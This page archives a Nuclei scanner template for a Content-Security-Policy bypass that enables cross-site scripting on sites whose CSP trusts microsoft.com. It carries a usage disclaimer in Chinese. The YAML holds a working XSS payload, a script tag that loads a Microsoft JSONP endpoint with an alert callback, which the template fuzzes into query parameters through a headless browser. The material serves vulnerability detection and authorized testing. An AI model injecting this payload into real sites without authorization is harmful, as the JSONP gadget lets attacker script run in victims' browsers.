---
title: 'microsoft-api-csp-bypass: Content-Security-Policy Bypass - Microsoft API'
cve: ''
severity: 中危
type: ''
vendor: microsoft
product: Microsoft API
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/microsoft-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/QDQ7xp1KTrlkGHIpGZKT_hQIdTyGiwtItyKV6yLiEvNg8lB2jLI-N9UlVnzN7B81d98a-0fewV5MurBOaRitdpCOEnMVioG1Lslpp0Q5iWe4CaNzp_zl
references:
- https://medium.com/@numanturle/microsoft-teams-cross-site-scripting-xss-bypass-csp-8b4a7f5fccbf
- https://www.gaissecurity.com/blog/microsoft-teams-cross-site-scripting-xss-bypass-csp-report
- https://infosecwriteups.com/bypass-csp-by-abusing-xss-filter-in-edge-43e9106a9754
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://learn.microsoft.com/en-us/answers/questions/5838861/apim-developer-portal-content-security-policy-(csp
- https://microsoftedge.microsoft.com/addons/detail/ddjfnijclkbmemjealgjknemhhljclbo
- https://www.cobalt.io/blog/csp-and-bypasses
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://learn.microsoft.com/en-us/sharepoint/dev/spfx/content-securty-policy-trusted-script-sources
---

# microsoft-api-csp-bypass: Content-Security-Policy Bypass - Microsoft API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QDQ7xp1KTrlkGHIpGZKT_hQIdTyGiwtItyKV6yLiEvNg8lB2jLI-N9UlVnzN7B81d98a-0fewV5MurBOaRitdpCOEnMVioG1Lslpp0Q5iWe4CaNzp_zl) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Microsoft API
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: microsoft-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Microsoft API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,microsoft-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "microsoft.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: microsoft_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://www.microsoft.com/en-us/research/wp-json?_jsonp=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "microsoft_api_csp_xss == true"
# digest: 4b0a00483046022100807a6fbb1f9fc4dbcf5d04f591f450493b4ca57a9ad1d5655660d47c4d4ee332022100b80f5e833e2be8c5f8c89b85332575bd59c94670f956888fb6548b8b72890329:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_microsoft-api-csp-bypass-content-security-policy-bypass-microsoft-api.yaml`](../../pocs/2025/2025_microsoft-api-csp-bypass-content-security-policy-bypass-microsoft-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/microsoft-api-csp-bypass.yaml
- https://medium.com/@numanturle/microsoft-teams-cross-site-scripting-xss-bypass-csp-8b4a7f5fccbf
- https://www.gaissecurity.com/blog/microsoft-teams-cross-site-scripting-xss-bypass-csp-report
- https://infosecwriteups.com/bypass-csp-by-abusing-xss-filter-in-edge-43e9106a9754
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://learn.microsoft.com/en-us/answers/questions/5838861/apim-developer-portal-content-security-policy-(csp
- https://microsoftedge.microsoft.com/addons/detail/ddjfnijclkbmemjealgjknemhhljclbo
- https://www.cobalt.io/blog/csp-and-bypasses
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://learn.microsoft.com/en-us/sharepoint/dev/spfx/content-securty-policy-trusted-script-sources
